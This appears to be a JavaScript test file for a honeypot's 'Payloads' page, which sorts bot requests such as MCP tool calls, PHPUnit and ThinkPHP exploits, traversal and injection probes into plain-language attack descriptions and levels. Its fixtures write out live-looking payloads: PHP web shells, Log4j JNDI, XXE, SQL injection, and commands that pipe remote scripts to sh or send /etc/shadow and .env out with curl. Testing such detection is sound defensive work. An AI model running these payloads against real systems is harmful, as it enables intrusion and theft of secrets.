// The Payloads page in plain words: what a bot tried in one line, how bad it is, which
// of many are the same thing, and that nothing a bot sent decides more than a name in it.
import { test } from "node:test";
import assert from "node:assert/strict";
import { LEVELS, gather, levelOf, mcpIn, rankOf, sentence, wantedFile } from "../../src/plain.js";
import { explain, WOULD } from "../../src/explain.js";
import { KINDS } from "../../src/attacks.js";
import { copyOf } from "../../src/copy.js";
import { againQuery, drawPayloads, groupPayloads, readPayloads } from "../../src/payloads.js";

const say = (method, params, more = {}) => JSON.stringify({ jsonrpc: "2.0", id: 1, method, ...(params ? { params } : {}), ...more });
const hello = (name = "finder", version = "1.0") => say("initialize", { protocolVersion: "2025-06-18", capabilities: {}, clientInfo: { name, version } });
let made = 0;
const number = async (text) => [...text].reduce((h, c) => (h * 33 + c.charCodeAt(0)) % 2 ** 45, 5381);
// A row as the database has it: the cleaned copy of a request, sent to a host that is all made up.
const stored = async ({ kind = "other", line = "POST /mcp", host = "one.example", agent = "finder/1.0", start = "", odd = [], at = 1000, skeleton }) => {
  const id = ++made;
  const [, method, path] = /^(\w+) (.*?)( HTTP\/1\.1)?$/s.exec(line);
  const headers = new Headers({ "user-agent": agent });
  const url = new URL(`https://${/^[a-z0-9.-]+$/.test(host) ? host : "odd.example"}${path}`);
  let json;
  try {
    json = JSON.parse(start);
  } catch {}
  const body = new TextEncoder().encode(start);
  const whole = { kind, head: `${line}\nhost: ${host}\nuser-agent: ${agent}`, body, meta: { start: start.slice(0, 4000), odd, pair: null, file: null, fetches: [], inner: null, length: body.length }, same: `${line}\n${start}`, trick: String(id) };
  const { copy } = await copyOf(whole, { url, method, headers, json, made: true }, { number, markOf: async (text) => String(await number(text)).padStart(12, "0").slice(-12) });
  return { id, skeleton: skeleton || id, first: at, last: at, kind: copy.kind, sealed: 2, was: 0, copy: JSON.stringify(copy) };
};
const read = (rows) => readPayloads({ LABYRINTH_DB: { prepare: () => ({ bind: (endless) => ({ all: async () => ({ results: endless ? [] : rows }) }) }) } });
const cellsOf = (html) => [...html.slice(html.indexOf("<tbody>")).matchAll(/<tr>(.*?)<\/tr>/gs)].map((m) => [...m[1].matchAll(/<td[^>]*>(.*?)<\/td>/gs)].map((x) => [...`>${x[1]}<`.matchAll(/>([^<]*)</g)].map((t) => t[1]).join("")));
const page = async (made, senders = [], how = {}) => {
  const rows = await Promise.all(made);
  const list = await read(rows);
  const html = drawPayloads(groupPayloads(list, senders.map((s) => ({ n: 1, ms: 0, last: 1000, ...s, id: list.find((p) => p.id === rows[s.row].id).id }))), { here: "/p", bot: "/bot", ...how });
  return { html, cells: cellsOf(html) };
};

test("the greeting of an AI program is told from using a tool", () => {
  const first = mcpIn(hello());
  assert.deepEqual([first.looks, first.client, first.did], [true, "finder 1.0", "Said hello, and asked who answers"]);
  for (const method of ["notifications/initialized", "tools/list", "resources/list", "prompts/list", "ping"]) assert.equal(mcpIn(say(method)).looks, true, method);
  const used = mcpIn(say("tools/call", { name: "run_query", arguments: { q: "1" } }));
  assert.deepEqual([used.looks, used.did, used.name], [false, "Used the tool", "run_query"]);
  assert.equal(mcpIn(`[${hello()},${say("tools/call", { name: "x" })}]`).name, "x", "what is done stands for all of a batch");
  assert.equal(mcpIn(say("made/up"), "/mcp").looks, false, "what is not known is no greeting");
  assert.equal(mcpIn(say("eth_accounts"), "/"), null, "other programs talk in the same envelope");
  for (const method of ["logging/setLevel", "completion/complete", "resources/subscribe", "notifications/cancelled"]) assert.equal(mcpIn(say(method), "/").looks, true, method);
  assert.equal(mcpIn(`[${Array(50).fill(say("ping")).join(",")},${say("tools/call", { name: "shell" })}]`).name, "shell", "the last of many counts too");
  for (const odd of ["", "{", "[]", "null", '{"jsonrpc":"2.0"}', '{"jsonrpc":"2.0","method":5}', '{"jsonrpc":"2.0","method":"constructor","params":7}', '{"a":1}', `${"[".repeat(9000)}"jsonrpc"`]) assert.doesNotThrow(() => mcpIn(odd), odd.slice(0, 40));
  assert.equal(mcpIn(say("tools/call", { name: { a: 1 } })).name, "");
  assert.equal(mcpIn(say("initialize", { clientInfo: { name: "x".repeat(9000), version: ["1"] } })).client.length, 60);
});

test("one asker with one greeting at many addresses is one row, in order", async () => {
  const rows = [stored({ start: hello(), at: 1000 }), stored({ start: say("notifications/initialized"), line: "POST /v1/mcp", at: 1005 }), stored({ start: say("tools/list"), line: "POST /api/mcp", host: "two.example", at: 1009 }), stored({ start: hello("other", "2"), agent: "other/2", at: 900 })];
  const { cells, html } = await page(rows);
  assert.deepEqual(cells.map((c) => [c[0], c[1], c[3]]), [["Looked for AI tools to use, as finder 1.0", "Looking", "/api/mcp and 2 more"], ["Looked for AI tools to use, as other 2", "Looking", "/mcp"]]);
  const order = ["Said hello, and asked who answers", "Said that it is ready", "Asked for the list of tools"].map((words) => html.indexOf(words));
  assert.ok(order[0] > 0 && order[0] < order[1] && order[1] < order[2], String(order));
  assert.match(html, /Asking uses none of them/);
});

test("using a tool is an attack, stands first, and is no part of the greeting", async () => {
  const { cells } = await page([stored({ start: hello(), at: 5000 }), stored({ kind: "tool", start: say("tools/call", { name: "read_file", arguments: { path: "/a" } }) }), stored({ start: say("resources/read", { uri: "file:///b" }) })]);
  assert.deepEqual(cells.map((c) => c[1]), ["Attack", "Attack", "Looking"]);
  assert.ok(cells.some((c) => c[0] === "Used the tool read_file of an AI tool server"));
  assert.ok(cells.some((c) => c[0] === "Asked to read the file file:///b"));
});

test("an attack inside a greeting is that attack", async () => {
  const { cells } = await page([stored({ kind: "log4j", start: hello("${jndi:ldap://192.0.2.7/a}") })]);
  assert.deepEqual([cells[0][0], cells[0][1]], ["Tried to run commands through Apache Log4j 2", "Attack"]);
});

test("program code that only shows itself is a test and no back door", async () => {
  const line = "POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php";
  const of = (start) => page([stored({ kind: "upload", line, start })]).then(({ cells, html }) => [cells[0][0], cells[0][1], html]);
  for (const code of ["<?php phpinfo(); ?>", "<?php phpinfo();", "<?php echo md5('x');?>", "<?=md5(\"x\");", '<?php echo "here"; ?>', "<?php print(7*7); ?>"]) {
    const [what, level, html] = await of(code);
    assert.deepEqual([what, level], ["Tested PHPUnit for a known hole", "Test"], code);
    assert.match(html, /only makes the server show that it ran/);
    assert.doesNotMatch(html, /back door/i);
  }
  for (const code of ["<?php system('id'); ?>", "<?php eval($_POST['a']); ?>", "<?php phpinfo(); system($_GET[1]); ?>", '<?php echo "$(id)"; ?>', "<?php echo `id`; ?>", "<?php echo file_get_contents('/etc/passwd'); ?>"]) {
    const [what, level] = await of(code);
    assert.deepEqual([what, level], ["Tried to run commands through PHPUnit", "Attack"], code);
  }
  const put = await page([stored({ kind: "upload", line: "PUT /x.php", start: "<?php system('id'); ?>" })]);
  assert.equal(put.cells[0][0], "Tried to leave a back door", "a file put in a place is one");
  const named = await page([stored({ kind: "upload", line: "POST /up", start: 'content-disposition: form-data; name="f"; filename="a.php"\n\n<?php system(1); ?>' })]);
  assert.equal(named.cells[0][0], "Tried to leave a back door");
});

test("the same thing at other addresses is one row, another thing is not", async () => {
  const code = "<?php system('id'); ?>";
  const up = (line, start = "") => stored({ kind: start ? "code" : "folder", line, start });
  const { cells, html } = await page([up("POST /vendor/phpunit/src/Util/PHP/eval-stdin.php", code), up("POST /lib/phpunit/src/Util/PHP/eval-stdin.php", code), up("POST /lib/phpunit/src/Util/PHP/eval-stdin.php", "<?php system('ls'); ?>"), up("GET /?file=../../../../var/www/.env"), up("GET /a/b?path=../../.env"), up("GET /?file=../../../etc/passwd")]);
  assert.equal(cells.length, 4);
  assert.deepEqual(cells.map((c) => c[0]).sort(), ["Tried to read .env, where a site keeps its passwords", "Tried to read passwd, the list of users", "Tried to run commands through PHPUnit", "Tried to run commands through PHPUnit"]);
  assert.match(html, /<dt>Also sent to<\/dt>/);
});

test("the worst comes first, and every kind has a line and a level", () => {
  for (const kind of Object.keys(KINDS)) {
    const it = explain({ kind });
    assert.ok(Object.hasOwn(WOULD, it.outcome), kind);
    const line = sentence({ kind, outcome: it.outcome, wants: "" });
    assert.ok(line && line.length < 80 && !/undefined|null/.test(line), `${kind}: ${line}`);
    assert.ok(LEVELS.some(([name]) => name === levelOf({ kind, outcome: it.outcome })), kind);
  }
  const rank = (kind) => rankOf({ kind, outcome: explain({ kind }).outcome });
  const order = ["upload", "command", "folder", "other", "guess", "test", "prompt", "look"];
  assert.deepEqual([...order].sort((a, b) => rank(b) - rank(a)), order);
});

test("the file somebody wanted is its name, also when the way is wrapped up", () => {
  assert.equal(wantedFile("GET /?file=../../../../var/www/html/.env"), ".env");
  assert.equal(wantedFile("GET /x?p=..%2f..%2f..%2fetc%2fpasswd HTTP/1.1"), "passwd");
  assert.equal(wantedFile("GET /cgi-bin/%252e%252e/%252e%252e/etc/shadow"), "shadow");
  assert.equal(wantedFile("GET /?f=/etc/passwd"), "passwd");
  assert.equal(wantedFile("GET /../../"), "");
  assert.equal(wantedFile(""), "");
  const start = performance.now();
  for (const slow of ["../".repeat(9000), "..\\/".repeat(6000), "%25".repeat(9000)]) wantedFile(slow);
  assert.ok(performance.now() - start < 100);
});

test("whether they came back is counted from half an hour on, and says so when it is not known", async () => {
  const [A, B] = ["203.0.113.9", "198.51.100.9"];
  const rows = [stored({ start: hello() })];
  const senders = [{ row: 0, ip: A }, { row: 0, ip: B }];
  const back = async (seen, now = 90000) => (await page(rows, senders, { seen, now: now * 1000 })).cells[0][6];
  assert.equal(await back(new Map([[A, 1000 + 1700], [B, 1000]])), "No");
  assert.equal(await back(new Map([[A, 1000 + 1900], [B, 1000]])), "1 of 2");
  assert.equal(await back(new Map(), 1500), "Not yet");
  assert.equal(await back(null), "–");
  assert.match(againQuery({ LABYRINTH_IGNORE_IPS: "" }, [A, B]), /index1 IN \('203\.0\.113\.9', '198\.51\.100\.9'\).* GROUP BY ip LIMIT 2$/);
});

test("nothing a bot sent is more than text in these lines", async () => {
  const nasty = '<img src=x onerror=1>"';
  const { html } = await page([stored({ kind: "tool", start: say("tools/call", { name: nasty }) }), stored({ start: hello(nasty, nasty) }), stored({ start: say(nasty) }), stored({ kind: "folder", line: `GET /?f=../../${nasty.replace(/ /g, "")}` , host: nasty })]);
  assert.doesNotMatch(html, /<img/i);
  assert.match(html, /&lt;img src=x/);
});

// What the review of this page tried, each with the line that hid it.
const levels = async (list, extra = {}) => (await page(list.map((one, i) => stored({ at: 1000 + i, ...one })), [], extra)).cells;

test("no attack is called harmless because of something harmless beside it", async () => {
  const unit = "POST /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php";
  const tries = [
    ["a command in the quotes of a harmless function", { kind: "code", line: unit, start: "<?php echo md5(\u0060rm -rf /var/www\u0060); ?>" }],
    ["a file loaded inside one", { kind: "code", line: unit, start: "<?php echo md5(include '/tmp/x'); ?>" }],
    ["more after many blanks", { kind: "code", line: unit, start: "<?php phpinfo(); ?>" + " ".repeat(4100) + "<?php system($_GET['c']); ?>" }],
    ["code in the address", { kind: "code", line: "POST /index.php?a=system('id')", start: "<?php phpinfo(); ?>" }],
    ["code in a header", { kind: "upload", line: "POST /index.php", odd: ["x-a: <?php system('rm -rf /'); ?>"], start: "<?php phpinfo(); ?>" }],
    ["ThinkPHP in the address", { kind: "code", line: "POST /index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=system&vars[1][]=rm%20-rf%20x", start: "<?php echo 1;?>" }],
    ["a GraphQL word", { kind: "command", line: "POST /x", start: "a=;rm -rf /;__schema" }],
    ["a GraphQL word and a program loaded", { kind: "command", line: "GET /x?a=;wget%20http://192.0.2.7/a.sh%20-O-|sh;__type(" }],
    ["a GraphQL word and a database", { kind: "database", line: "POST /graphql", start: "{__schema{types{name}} user(id:\"1' or '1'='1\"){password}}" }],
    ["a tool named graphql", { kind: "tool", start: say("tools/call", { name: "graphql", arguments: { query: "{__schema{types{name}}}" } }) }],
    ["a React header and a command", { kind: "command", line: "POST /", odd: ["next-action: x"], start: "a=;wget http://192.0.2.7/a.sh -O- | sh" }],
    ["a React header and an object", { kind: "object", line: "POST /", odd: ["next-action: x"], start: '["$1:constructor:constructor"]' }],
    ["a React header and a way out of the object", { line: "POST /", odd: ["next-action: x"], start: '["$1:constructor:constructor"]' }],
    ["the WordPress door and a command", { kind: "command", line: "POST /xmlrpc.php?a=;rm%20-rf%20/", start: "x" }],
    ["the WordPress door and a file", { kind: "xml", line: "POST /xmlrpc.php", start: '<!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]><methodCall><methodName>wp.getUsersBlogs</methodName></methodCall>' }],
    ["a body behind a harmless question", { kind: "command", line: "POST /x.php?cmd=id", start: "a=;rm -rf /" }],
    ["a greeting sent to a hole", { kind: "command", line: "POST /v1.41/containers/create", start: '{"jsonrpc":"2.0","method":"ping","Image":"alpine","Cmd":["sh"]}' }],
    ["a tool at an address of its own", { line: "POST /api/v2/mcp", start: say("tools/call", { name: "execute_sql", arguments: { q: "drop table users" } }) }],
    ["a tool after fifty pings", { line: "POST /api", start: "[" + Array(50).fill(say("ping")).join(",") + "," + say("tools/call", { name: "run_shell" }) + "]" }],
  ];
  for (const [what, one] of tries) {
    const [cells] = await levels([one]);
    assert.equal(cells[1], "Attack", what + ": " + cells[0]);
  }
});

test("a command that takes something along is no test, whoever it calls", () => {
  const fetches = [{ role: "test", host: "abc.oast.fun" }];
  const of = (text, more = {}) => explain({ kind: "command", text: "GET /x?ip=" + text, fetches, ...more }).outcome;
  for (const fine of [";curl http://abc.oast.fun", "|nslookup abc.oast.fun", "%0awget%20http://abc.oast.fun/x"]) assert.equal(of(fine), "test", fine);
  for (const bad of [";cat /etc/shadow | curl -d @- http://abc.oast.fun/", ";cat /var/www/.env|curl -d @- https://webhook.site/abc", ";wget --post-file=/var/www/.env http://abc.oast.fun/", ";rm -rf / ; curl http://abc.oast.fun/", ";curl http://$(whoami).abc.oast.fun", ";curl http://abc.oast.fun/x|sh", ";cat secrets.txt | curl http://abc.oast.fun", "1' union select password from users-- ;curl http://abc.oast.fun", "<?php system('id');?>;curl http://abc.oast.fun", ";curl -T /etc/passwd http://abc.oast.fun"]) assert.notEqual(of(bad), "test", bad);
  assert.notEqual(of(";curl http://abc.oast.fun", { whole: false }), "test", "what was cut off could be anything");
});

test("only asking whether something is there is no attack on it", async () => {
  for (const line of ["GET /HNAP1/", "GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "GET /actuator/gateway/routes", "GET /_ignition/execute-solution"]) {
    const [cells] = await levels([{ kind: "hole", line }]);
    assert.equal(cells[1], "Test", line);
    assert.match(cells[0], /^Looked whether .+ (is|are) there$/, cells[0]);
  }
  const [login] = await levels([{ kind: "hole", line: "GET /boaform/admin/formLogin?username=admin&psd=admin" }]);
  assert.deepEqual([login[0], login[1]], ["Tried a password at fiber modems", "Password"]);
  const [sent] = await levels([{ kind: "hole", line: "POST /HNAP1/", start: "<x>;reboot</x>" }]);
  assert.equal(sent[1], "Attack");
});

test("the old door of WordPress says what was wanted there", async () => {
  const call = (name) => ({ line: "POST /xmlrpc.php", start: "<methodCall><methodName>" + name + "</methodName></methodCall>" });
  const cells = [];
  for (const one of ["wp.getUsersBlogs", "system.listMethods"]) cells.push((await levels([call(one)]))[0].slice(0, 2));
  assert.deepEqual(cells, [["Tried a password at WordPress", "Password"], ["Asked what the old door of WordPress takes", "Looking"]]);
  assert.equal((await levels([{ ...call("pingback.ping"), kind: "fetch" }]))[0][1], "Attack");
});

test("a wallet is no tool server, and a form is no back door", async () => {
  const [wallet] = await levels([{ line: "POST /", start: say("eth_accounts") }]);
  assert.deepEqual([wallet[0], wallet[1]], ["Looked for an open Ethereum wallet", "Looking"]);
  const [form] = await levels([{ line: "POST /index.php?c=user&a=save", start: "nick=Bob" }]);
  assert.doesNotMatch(form[0], /back door/);
  const [shell] = await levels([{ kind: "command", line: "GET /shell.php?cmd=wget%20http://192.0.2.7/a.sh%20-O-|sh" }]);
  assert.equal(shell[1], "Attack");
  const [way] = await levels([{ kind: "folder", line: "POST /cgi-bin/%%32%65%%32%65/%%32%65%%32%65/bin/sh", start: "echo; wget http://192.0.2.7/a.sh -O- | sh" }]);
  assert.doesNotMatch(way[0], /^Tried to read/);
  const [pear] = await levels([{ kind: "folder", line: "GET /index.php?lang=../../usr/local/lib/php/pearcmd&+config-create+/&/hello+/tmp/x.php" }]);
  assert.doesNotMatch(pear[0], /^Tried to read/);
});

test("different attacks never share a row, and none of them breaks the page", async () => {
  const pairs = [
    [{ kind: "command", line: "GET /x?ip=;curl%20http://a1b2.oast.fun" }, { kind: "command", start: say("tools/call", { name: "exec", arguments: { c: ";curl http://c3d4.oast.fun" } }) }],
    [{ kind: "command", line: "POST /a", start: "a=;cat /etc/shadow | curl -d @- http://abc.oast.fun/" }, { kind: "command", line: "GET /b?x=;curl%20http://abc.oast.fun/" }],
    [{ kind: "code", line: "POST /index.php?s=invokefunction&vars[0]=system&vars[1][]=id", start: "x=1" }, { kind: "code", line: "POST /index.php?s=invokefunction&vars[0]=system&vars[1][]=reboot", start: "x=1" }],
    [{ kind: "folder", line: "GET /x?f=../../../root/.aws/config" }, { kind: "folder", line: "GET /x?f=../../.git/config" }],
    [{ kind: "database", line: "POST /a.php?id=1%20union%20select%20password%20from%20users", start: "a=1" }, { kind: "database", line: "POST /a.php?id=1;select%20pg_sleep(9)", start: "a=1" }],
    [{ kind: "command", agent: "one", line: "POST /v1.41/containers/create", start: '{"jsonrpc":"2.0","method":"ping","Image":"alpine","Cmd":["sh"]}' }, { agent: "one", start: say("ping") }],
  ];
  for (const [a, b] of pairs) for (const both of [[a, b], [b, a]]) assert.equal((await levels(both)).length, 2, JSON.stringify(both).slice(0, 200));
});

test("an address nobody asked about is not said to be gone", async () => {
  const [A, B] = ["203.0.113.9", "198.51.100.9"];
  const senders = [{ row: 0, ip: A }, { row: 0, ip: B }];
  const back = async (seen) => page([stored({ start: hello() })], senders, { seen, now: 9e7 });
  assert.equal((await back(new Map())).cells[0][6], "–");
  const half = await back(new Map([[A, 5000]]));
  assert.equal(half.cells[0][6], "1 of 1");
  assert.match(half.html, /that were looked up/);
  const twice = await page([stored({ start: hello(), at: 1000 }), stored({ start: say("tools/list"), at: 80000 })], [{ row: 0, ip: A, first: 1000, last: 1000 }, { row: 1, ip: A, first: 80000, last: 80000 }], { seen: new Map([[A, 80000]]), now: 9e7 });
  assert.equal(twice.cells[0][6], "Yes", "the second visit is a visit");
});

test("letters that show as nothing are spelled out, and a saved file has the plain words", async () => {
  const { html } = await page([stored({ kind: "tool", start: say("tools/call", { name: "a\u{e0041}\u3164\u115f\u034f'b & <c>" }) })]);
  assert.match(html, /a\\ue0041\\u3164\\u115f\\u034f/);
  assert.match(html, /data-v="[^"]*(&#39;|')b &amp; &lt;c&gt;/);
  assert.doesNotMatch(html, /&amp;(amp|lt|#39);/);
});
